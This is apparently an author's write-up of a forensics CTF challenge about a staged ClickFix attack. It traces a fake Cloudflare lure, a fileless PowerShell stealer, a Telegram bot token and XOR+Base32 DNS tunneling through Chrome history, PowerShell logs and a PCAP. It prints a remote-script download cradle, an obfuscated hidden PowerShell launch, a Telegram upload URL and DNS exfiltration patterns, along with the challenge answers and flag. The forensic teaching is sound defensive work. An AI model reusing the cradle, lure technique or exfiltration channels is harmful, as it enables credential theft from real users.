---
title: "Writeup Forensics challenge GTA 6 Securinets TEK-UP friendly CTF 2026"
published: 2026-12-18
cover: "./img/gta6/lure-page.png"
description: "Author writeup for my GTA 6 forensics challenge: a ClickFix lure, a fileless PowerShell stealer, a Telegram bot token hidden by string reversal, and XOR + Base32 DNS tunneling, solved from Chrome history, PowerShell logs and a PCAP."
tags: [CTF, DFIR, Forensics, ClickFix, PowerShell, Wireshark, ChromeForensics, DNSTunneling]
category: CTF Write-ups
draft: false
---

## Overview

**GTA 6** is a forensics challenge I wrote. It's an incident response case built from a ClickFix attack I staged on a Windows VM and then collected with KAPE.

> Salma, a university student, went looking for a free download of GTA VI. Not long after, her security tools stopped working and her browser data was stolen.
>
> You are the incident responder. Download the evidence archive (`handout.zip`), investigate it, then connect to the instance and answer all 10 questions to get the flag.

The cover image is the page Salma landed on. It looks like a Cloudflare "verify you are human" check, but the steps it gives (`Win + X`, `I`, `Ctrl + V`, `Enter`) make the victim open PowerShell and paste a command that the page has already put on her clipboard. That is **ClickFix**: the user runs the malware herself, so no exploit is needed.

Below is the intended solve path, one question at a time, with the tool I'd use at each step.

| Field | Value |
|---|---|
| **Category** | Forensics / DFIR |
| **Difficulty** | Hard |
| **Author** | xDU0 |
| **Format** | `nc` service, 10 chained questions, one flag at the end |

### Evidence

| Artifact | What it gives you |
|---|---|
| `evidence.pcapng` | The lure page HTML, DNS tunnel queries, a decoy HTTP flag, background noise |
| Chrome `History` (SQLite) | Search terms, the lure URL, visit timestamps |
| `Microsoft-Windows-PowerShell%4Operational.evtx` | The stealer script (4103/4104) and what it executed |
| Sysmon / Defender / Security EVTX | Supporting timeline (file creation, Defender registry tampering) |

**Tools:** DB Browser for SQLite, Wireshark, Event Viewer, CyberChef, a bit of Python.

## Timeline (UTC)

| Time | Event | Source |
|---|---|---|
| 01:29:59 | Google search: *gta 6 download pc free* | Chrome History |
| 01:31:29 | Google search: *gta 6 free download pc crack* | Chrome History |
| 01:35:04 | Visits `http://192.168.0.226:8080/` (directory listing) | Chrome History |
| 01:35:07 | First visit to `lure.html`, "Just a moment..." | Chrome History |
| 01:48:29 → 01:57:08 | Three more visits to the lure (visit IDs 25, 29, 30) | Chrome History |
| 01:57:31 | `powershell -w h -ep bypass -e ...` starts running the stealer | PowerShell 4103 |
| 01:57:31 → 01:57:40 | Staging, Defender tampering, DNS tunnel, Telegram upload | PowerShell 4103/4104, PCAP |

Event Viewer shows these as **02:57** because it displays local time (UTC+1). Keep everything in UTC when you write a timeline.

---

## Q1: Evidence integrity

> What is the SHA256 hash of handout.zip?

Before opening anything, hash the evidence so you can later prove you analysed the exact file you were given.


![SHA256 hash](./img/gta6/hash.png)

**Answer:** `F63116041287700427BC13161486E691C1CAB9AEFF39D432516197D525CD2DCF`

---

## Q2: The lure server

> Examine Chrome History (urls table, title column). What is the IP:PORT of the server hosting the lure page?

Chrome's browsing history is a SQLite database called `History` (no file extension). In the KAPE output it's at `C\Users\salma\AppData\Local\Google\Chrome\User Data\Default\`.

![Chrome profile folder in the KAPE collection](./img/gta6/chrome-profile-history.png)

Open it in **DB Browser for SQLite**, go to **Browse Data**, and choose the `urls` table.

![Choosing the urls table](./img/gta6/dbbrowser-urls-table.png)

Read the table from top to bottom and the story is clear. Salma searches for *gta 6 download pc free* and *gta 6 free download pc crack*, browses a directory listing at a private IP, and then opens a page titled **"Just a moment..."**. That's the title of Cloudflare's real challenge page, which is why it was chosen. Cloudflare doesn't serve that page from a LAN address on port 8080, though.

![The urls table with the lure page highlighted](./img/gta6/q2-urls-lure.png)

```sql
SELECT id, url, title, visit_count FROM urls WHERE title = 'Just a moment...';
-- 22 | http://192.168.0.226:8080/lure.html | Just a moment... | ...
```

**Answer:** `192.168.0.226:8080`

---

## Q3: Decoding the ClickFix payload

> The lure page copies a command with a Base64 PowerShell payload (-e). Decode it. What is the full URL of the remote script?

The KAPE collection doesn't include the page itself, but the HTTP response is in the PCAP. In Wireshark, go to **File → Export Objects → HTTP**, select `lure.html` from `192.168.0.226:8080` and save it.

![Exporting lure.html from the PCAP](./img/gta6/q3-export-http-objects.png)

There are also several `collect` POSTs to `analytics-collect0r.com` in that list. Remember that domain, because it comes back later as a trap.

Opening `lure.html` in an editor shows the clipboard trick:

![The ClickFix JavaScript inside lure.html](./img/gta6/q3-lure-enc.png)

- `_0x4f` holds three hex-escaped strings: `p^o^w^e^r^s^h^e^l^l` (caret-obfuscated `powershell`), `-w h -ep bypass` and `-e`.
- `_cmd` puts them together as `cmd /c "p^o^w^e^r^s^h^e^l^l -w h -ep bypass -e <_enc>"`.
- `_copyPayload()` writes `_cmd` to the clipboard with `navigator.clipboard.writeText`. If that isn't available, it falls back to a hidden `<textarea>` and `execCommand('copy')`.

So when Salma pressed `Ctrl + V` in PowerShell, she pasted a hidden, policy-bypassing PowerShell launch with a Base64 payload.

To decode `_enc`, keep in mind that PowerShell's `-EncodedCommand` is Base64 of **UTF-16LE** text, not ASCII. If you decode it as plain Base64, you get readable letters separated by null bytes. In CyberChef, add **From Base64 → Decode text (UTF-16LE 1200)**:

![CyberChef decoding the payload as UTF-16LE](./img/gta6/q3-cyberchef-utf16le.png)

```powershell
IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/xDU00/gta6-update/main/verify.ps1')
```

This is a classic download cradle: it fetches the script and runs it in memory with `IEX`, so nothing is ever written to disk.

**Answer:** `https://raw.githubusercontent.com/xDU00/gta6-update/main/verify.ps1`

---

## Q4: Chrome timestamp

> In the visits table, the THIRD visit to the lure page is visit_id=29. Convert its raw timestamp to UTC.

`urls` has one row per page, and `visits` has one row per visit. In `visits`, the `url` column is a foreign key to `urls.id`, so the lure's visits are the rows where `url = 22`: IDs 24, 25, **29** and 30.

![visits table, row 29 is the third visit to url 22](./img/gta6/q4-visits-29.png)

The raw `visit_time` is `13439526835772334`. Chrome counts **microseconds since 1601-01-01 UTC**, the Windows/WebKit epoch. To convert it to Unix time:

```
13439526835772334 / 1,000,000  = 13439526835 s since 1601
13439526835 − 11644473600      = 1795053235  (Unix seconds)
```

`11644473600` is the number of seconds between 1601-01-01 and 1970-01-01. Put the result into any Unix converter:

![1795053235 in an epoch converter](./img/gta6/q4-epochconverter.png)

Or let SQLite do it, which also gives you a clean timeline of every lure visit:

```sql
SELECT v.id, v.visit_time,
       datetime(v.visit_time / 1000000 - 11644473600, 'unixepoch') AS utc
FROM visits v JOIN urls u ON v.url = u.id
WHERE u.url LIKE '%lure%'
ORDER BY v.visit_time;
```

Note that the epoch converter shows local time as 02:53:55. The question asks for UTC.

**Answer:** `2026-11-19 01:53:55`

---

## Q5: Victim hostname

> The stealer wrote a manifest (report.cfg), logged in PowerShell Operational events (EID 4103). What is the victim's hostname?

Open `Microsoft-Windows-PowerShell%4Operational.evtx` in Event Viewer (**Action → Open Saved Log**). It contains thousands of events, mostly normal module loading, so filter it right away. **Filter Current Log → Event IDs: 4103**:

![Filtering the PowerShell log to 4103](./img/gta6/q5-filter-4103.png)

Two PowerShell event IDs matter here:

- **4104, Script Block Logging:** the *code* PowerShell compiled.
- **4103, Module Logging:** each cmdlet that *executed*, with its parameter values already resolved. This is where `report.cfg` is written with `Set-Content`, and where `hostname=` gets its real value.

Every event in the stealer's run also carries the machine name in its header:

![4103 event from DESKTOP-91DLOAQ](./img/gta6/q5-4103-computer.png)

The manifest written by `Set-Content` agrees:

```
[sysdiag_report]
hostname=DESKTOP-91DLOAQ
username=salma
cookies=47
passwords=12
discord_tokens=2
total_items=61
xor_key=66
exfil_method=dns+telegram
staging=C:\Users\salma\AppData\Local\Temp\sysdiag_20261114
```

These 4103 events also prove execution. Their *Context* block shows `Host Application = powershell -w h -ep bypass -e SQBFAFgA...`, which is the same Base64 we pulled out of the lure in Q3. Salma pasted it and ran it.

**Answer:** `DESKTOP-91DLOAQ`

---

## Q6: Telegram bot token

> The bot token was obfuscated inside the PowerShell script that ran on the host. Recover the script from the PowerShell logs and reconstruct the full bot token.

`verify.ps1` was never saved to disk, and the GitHub URL no longer serves it, so the logs are the only copy. Because the cradle used `IEX`, PowerShell module logging recorded a **4103 `Invoke-Expression` event whose `Command` parameter contains the entire downloaded script**. Its header block shows how the token is stored:

![The stealer's variables inside the Invoke-Expression 4103 event](./img/gta6/q6-4103-token-parts.png)

```powershell
$xorKey        = 0x42
$botTokenPart1 = "pQm2v9KxHAA"
$botTokenPart2 = "6501293847"
$telegramAPI   = "https://api.telegram.org"

$p1 = -join ($botTokenPart1[-1..-($botTokenPart1.Length)])
$p2 = -join ($botTokenPart2[-1..-($botTokenPart2.Length)])
$fullToken = "${p2}:${p1}"
```

`$s[-1..-($s.Length)]` builds the index list `-1, -2, … -n`. Negative indexes count from the end of the string, so that reads it backwards, and `-join` turns the characters back into a string. Each half is just **reversed**. The order also matters: the numeric bot ID (`$p2`) goes **before** the colon.

CyberChef's **Reverse** operation (by character) does the same thing:

![Reversing botTokenPart1](./img/gta6/q6-reverse-part1.png)

![Reversing the bot ID gives back the stored botTokenPart2, so the two match](./img/gta6/q6-reverse-part2.png)

| Variable | Stored | Reversed |
|---|---|---|
| `$botTokenPart2` | `6501293847` | `7483921056` |
| `$botTokenPart1` | `pQm2v9KxHAA` | `AAHxK9v2mQp` |

A second way to get it: search further down the 4103 events and you'll find the actual upload call, with the URL already put together:

```
ParameterBinding(Invoke-WebRequest): name="Uri"; value="https://api.telegram.org/bot7483921056:AAHxK9v2mQp/sendDocument"
TerminatingError(Invoke-WebRequest): "{"ok":false,"error_code":401,"description":"Unauthorized"}"
```

Telegram returned `401` (the bot was dead), but the attempt still happened and the token is an IOC. This is the lesson of the question: **obfuscation inside a script doesn't survive module logging**, because 4103 records the values the cmdlet actually received.

**Answer:** `7483921056:AAHxK9v2mQp`

---

## Q7: The XOR key

> The key is NOT in the script. Find the 'data-cv-token' attribute in the lure page (from the PCAP) and Base64-decode it.

Go back to the `lure.html` we exported in Q3. In the fake Cloudflare footer there's a `<span>` with two `data-cv-*` attributes, which look like ordinary verification metadata:

![data-cv-token in the lure footer](./img/gta6/q7-cv-token.png)

```html
<span id="cf-footprint" data-cv-token="Q0YtUkFZLTB4NDI=" data-cv-session="a3d9f1"></span>
Ray ID: 8f4a2b-42-TUN
```

Base64-decode the token:

![CyberChef: Q0YtUkFZLTB4NDI= → CF-RAY-0x42](./img/gta6/q7-cyberchef-base64.png)

`CF-RAY-0x42`: the key is disguised as a Cloudflare Ray ID. The visible `Ray ID: 8f4a2b-42-TUN` repeats the `42`, and the manifest from Q5 says `xor_key=66` (decimal 66 = `0x42`).

**Answer:** `0x42`

---

## Q8: Finding the DNS tunnel

> Among thousands of DNS queries, which base domain is the tunnel endpoint?

The capture has 3,881 packets, and most of the DNS traffic is ordinary browsing. A DNS tunnel looks like one base domain receiving many unique, structured or random-looking subdomains. The quickest way to spot it is to count queries by base domain:

```bash
tshark -r evidence.pcapng -Y 'dns.flags.response == 0' -T fields -e dns.qry.name \
  | awk -F. '{print $(NF-1)"."$NF}' | sort | uniq -c | sort -rn | head
```

Once `cdn-telemetry.xyz` shows up, filter on it in Wireshark:

```
dns.qry.name contains "cdn-telemetry.xyz"
```

![The tunnel queries to cdn-telemetry.xyz](./img/gta6/q8-dns-tunnel.png)

The queries follow a clear protocol:

```
hdr.gers4lzd.cdn-telemetry.xyz      ← header: encoded username
c.0.sess47.cdn-telemetry.xyz        ← 47 cookies
p.0.cred12.cdn-telemetry.xyz        ← 12 passwords
d.0.dtok2.cdn-telemetry.xyz         ← 2 Discord tokens
data.chunk1..5.encrypted.cdn-telemetry.xyz
fin.ack.complete.cdn-telemetry.xyz
```

The domain name sounds like a CDN, but the traffic doesn't behave like one. Every query gets `No such name` (NXDOMAIN, with an SOA from the `.xyz` registry). Real CDN lookups resolve. Here the data is in the queries themselves, and the answers don't matter.

**Answer:** `cdn-telemetry.xyz`

---

## Q9: Staging directory

> What is the full path of the staging directory?

In the script text, the path is still a variable:

```powershell
$stagingDir = "$env:TEMP\sysdiag_20261114"
```

`%TEMP%` is different for every user, so we need the value it resolved to on this machine. That is again in **4103**. With the log filtered to 4103, use **Find** to search for `sysdiag`, then step through the hits until you reach the cmdlets that touched the folder. `Compress-Archive` zips the manifest before the Telegram upload, and its `Path` and `DestinationPath` bindings give the full path:

![Compress-Archive 4103 event with the resolved staging path](./img/gta6/q9-compress-archive.png)

```
CommandInvocation(Compress-Archive): "Compress-Archive"
ParameterBinding(Compress-Archive): name="Path"; value="C:\Users\salma\AppData\Local\Temp\sysdiag_20261114\report.cfg"
ParameterBinding(Compress-Archive): name="DestinationPath"; value="C:\Users\salma\AppData\Local\Temp\sysdiag_20261114\report.zip"
```

The `staging=` line of the manifest (Q5) confirms it. The name `sysdiag_` is meant to pass for a Windows diagnostics folder. In a real incident, this is where you'd go next for disk triage: `ld.dat`, `ck.dat`, `ls.json`, `report.cfg` and `report.zip`.

**Answer:** `C:\Users\salma\AppData\Local\Temp\sysdiag_20261114`

---

## Q10: Decoding the exfiltration

> The first DNS exfil query is `hdr.gers4lzd.cdn-telemetry.xyz`. 'gers4lzd' is the victim username, XOR-encrypted then Base32-encoded. Decode it using the key from question 7.

The stealer encoded the data as `plaintext → XOR 0x42 → Base32 → lowercase`. To decode, undo the steps in reverse order: uppercase, Base32-decode, then XOR with `0x42`. The script's `ConvertTo-Base32` writes no `=` padding, but `gers4lzd` is exactly 8 characters, so none is needed here.

```python
import base64
label = "gers4lzd".upper()
raw = base64.b32decode(label + "=" * (-len(label) % 8))
print(raw.hex())                       # 31232e2f23
print(bytes(b ^ 0x42 for b in raw))    # b'salma'
```

In CyberChef: **To Upper case → From Base32 → XOR (key `42`, HEX)**.

| Step | Value |
|---|---|
| DNS label | `gers4lzd` |
| Base32 decode | `31 23 2e 2f 23` |
| XOR `0x42` | `73 61 6c 6d 61` → `salma` |

The plaintext matches the `username=salma` in the manifest, which ties the network evidence and the host evidence together.

**Answer:** `salma`

---

## Flag

```
[10/10] Final step. The first DNS exfil query is:
    hdr.gers4lzd.cdn-telemetry.xyz
...
> salma
Correct.

Flag: Securinets{g4m3_0v3r_y0u_g0t_h4ck3d_n00b}
```

## Attack chain

1. **Initial access:** a search for a cracked GTA 6 leads to a fake Cloudflare "Just a moment..." page on `192.168.0.226:8080`.
2. **Execution (ClickFix):** the page fills the clipboard with `cmd /c "p^o^w^e^r^s^h^e^l^l -w h -ep bypass -e ..."`, and the victim pastes it into PowerShell.
3. **Ingress:** the cradle downloads `verify.ps1` from GitHub and runs it in memory with `IEX`.
4. **Collection:** browser data, cookies, Local State and Discord tokens are staged in `%TEMP%\sysdiag_20261114`, and a `report.cfg` manifest is written.
5. **Defense evasion:** Defender policy keys (`DisableAntiSpyware`, `DisableRealtimeMonitoring`, …) and a `%TEMP%` exclusion are set, then removed again.
6. **Exfiltration:** the data goes out over DNS to `cdn-telemetry.xyz` (XOR `0x42` + Base32) and over the Telegram Bot API (`sendDocument`).

## IOCs

| Type | Value |
|---|---|
| URL | `http://192.168.0.226:8080/lure.html` |
| URL | `https://raw.githubusercontent.com/xDU00/gta6-update/main/verify.ps1` |
| Domain | `cdn-telemetry.xyz` |
| Domain (decoy) | `analytics-collect0r.com` |
| Telegram bot | `7483921056:AAHxK9v2mQp` |
| Path | `C:\Users\salma\AppData\Local\Temp\sysdiag_20261114` |
| Host | `DESKTOP-91DLOAQ` (user `salma`) |

## MITRE ATT&CK

| Technique | ID |
|---|---|
| User Execution: Malicious Copy and Paste (ClickFix) | T1204.004 |
| Command and Scripting Interpreter: PowerShell | T1059.001 |
| Obfuscated Files or Information | T1027 |
| Ingress Tool Transfer | T1105 |
| Credentials from Web Browsers | T1555.003 |
| Local Data Staging | T1074.001 |
| Impair Defenses: Disable or Modify Tools | T1562.001 |
| Exfiltration Over Alternative Protocol (DNS) | T1048 |
| Exfiltration Over Web Service | T1567 |